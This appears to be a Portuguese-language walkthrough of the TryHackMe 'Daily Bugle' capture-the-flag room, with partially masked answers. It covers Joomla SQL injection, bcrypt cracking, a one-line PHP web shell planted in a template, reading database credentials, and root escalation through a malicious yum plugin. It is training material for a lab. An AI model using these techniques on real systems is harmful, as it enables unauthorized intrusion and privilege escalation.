# Daily Bugle

Sala: [Daily Bugle](https://tryhackme.com/room/dailybugle) · Challenge · Hard

Inicie a máquina alvo da sala e use a Kali local conectada à VPN. Substitua `<IP>` pelo endereço exibido na tarefa. A primeira tarefa pede a leitura da notícia na página inicial; a última é apenas um convite para compartilhar caminhos alternativos e não requer texto.

## 1. Identificar o Joomla

```bash
export IP=<IP>
nmap -Pn -sC -sV -p22,80,3306 "$IP"
curl -s "http://$IP/" | head -n 30
curl -s "http://$IP/administrator/manifests/files/joomla.xml" | grep -i version
```

A manchete da página inicial identifica o assaltante. O manifesto XML revela a versão exata do Joomla; copie-a para a primeira pergunta da tarefa 2. O `robots.txt` também indica o diretório `/administrator/`.

### Tarefa 1, pergunta 1 - Access the web server, who robbed the bank?

Leia a manchete do artigo principal em `http://<IP>/`. O texto nomeia quem assaltou o banco; copie o nome exibido na notícia, sem inferi-lo apenas pelo tema do site.

Resposta: `Spi...`

### Tarefa 2, pergunta 1 - What is the Joomla version?

Consulte o manifesto `administrator/manifests/files/joomla.xml` com o `curl` acima. A tag `<version>` fornece a cadeia exata solicitada.

Resposta: `3.7...`

## 2. Obter acesso ao administrador

A versão da sala é vulnerável à injeção SQL **CVE-2017-8917** no componente `com_fields`, parâmetro `list[fullordering]`. A tarefa sugere um script Python em vez de SQLMap. Use o [Joomblah, portado para Python 3](https://github.com/teranpeterson/Joomblah), para extrair o usuário e o hash bcrypt da tabela de usuários:

```bash
git clone https://github.com/teranpeterson/Joomblah.git
python3 Joomblah/joomblah.py "http://$IP"
```

Guarde apenas o hash bcrypt obtido para testar uma lista de senhas localmente. A saída da ferramenta identifica o usuário administrativo. Exemplo com John the Ripper:

```bash
printf '%s\n' '<HASH_BCRYPT_EXTRAIDO>' > /tmp/dailybugle.hash
john --format=bcrypt --wordlist=/usr/share/wordlists/rockyou.txt /tmp/dailybugle.hash
john --show --format=bcrypt /tmp/dailybugle.hash
```

### Tarefa 2, pergunta 2 - What is Jonah's cracked password?

Confirme que o usuário retornado pelo Joomblah é Jonah e leia a senha emitida por `john --show`. Valide o par no login `/administrator/` antes de copiar a senha como resposta.

Resposta: `spi...`

Entre em `http://<IP>/administrator/` com o usuário e a senha recuperados. Em **Extensions → Templates → Templates**, abra o template ativo e edite um arquivo PHP acessível pela web, como `error.php`. Salve uma linha temporária para executar comandos nesta máquina da sala:

```php
<?php if (isset($_GET['c'])) { system($_GET['c']); } ?>
```

Confirme a execução acessando `http://<IP>/templates/<TEMPLATE>/error.php?c=id`. Se o arquivo editado foi `index.php`, ajuste o caminho. A aplicação é executada pelo usuário de serviço do Apache.

## 3. Usuário comum e flag

O arquivo `configuration.php` do Joomla contém a senha do banco. Leia-o pelo acesso recém-obtido:

```bash
curl -sG "http://$IP/templates/<TEMPLATE>/error.php" \
  --data-urlencode 'c=cat /var/www/html/configuration.php'
```

Identifique o usuário local em `/home` ou `/etc/passwd`. Teste a senha encontrada no login SSH de `jjameson` e leia a flag no diretório pessoal:

```bash
ssh jjameson@"$IP"
cat ~/user.txt
sudo -l
```

### Tarefa 2, pergunta 3 - What is the user flag?

Confirme o login SSH como `jjameson` com `whoami` e leia `cat ~/user.txt`. Copie a linha integral desse arquivo.

Resposta: `27a...`

O `sudo -l` mostra permissão para executar `yum` como root. O gerenciador permite carregar plugins Python de uma pasta controlada pelo usuário. Crie uma configuração temporária que ativa um plugin para ler a flag final:

```bash
TF=$(mktemp -d)
cat >"$TF/x" <<EOF
[main]
plugins=1
pluginpath=$TF
pluginconfpath=$TF
EOF
cat >"$TF/y.conf" <<'EOF'
[main]
enabled=1
EOF
cat >"$TF/y.py" <<'EOF'
import os
import yum
from yum.plugins import PluginYumExit, TYPE_CORE, TYPE_INTERACTIVE
requires_api_version = '2.1'
def init_hook(conduit):
    os.system('cat /root/root.txt')
EOF
sudo /usr/bin/yum -c "$TF/x" --enableplugin=y clean all
```

### Tarefa 2, pergunta 4 - What is the root flag?

O `init_hook` do plugin executa `cat /root/root.txt` sob o `yum` autorizado por sudo. Copie a flag emitida no terminal após `clean all` e confirme que a execução não falhou antes de limpar o template e os arquivos temporários.

Resposta: `eec...`

Esse é o mecanismo de [plugin do `yum` descrito pelo GTFOBins](https://gtfobins.org/gtfobins/yum/). Remova o código colocado no template e os arquivos temporários após a leitura. Encerre a máquina alvo ao concluir a sala.

### Tarefa 3, pergunta 1 - compartilhar outro caminho

Leia o convite para discutir alternativas no fórum da sala. Esta tarefa não exige texto nem exploração adicional; marque sua conclusão após as flags anteriores.

Resposta: Sem resposta; clique em **Check**.

## Arquivos auxiliares

Não há script auxiliar local. Os comandos usados na sala estão descritos acima.
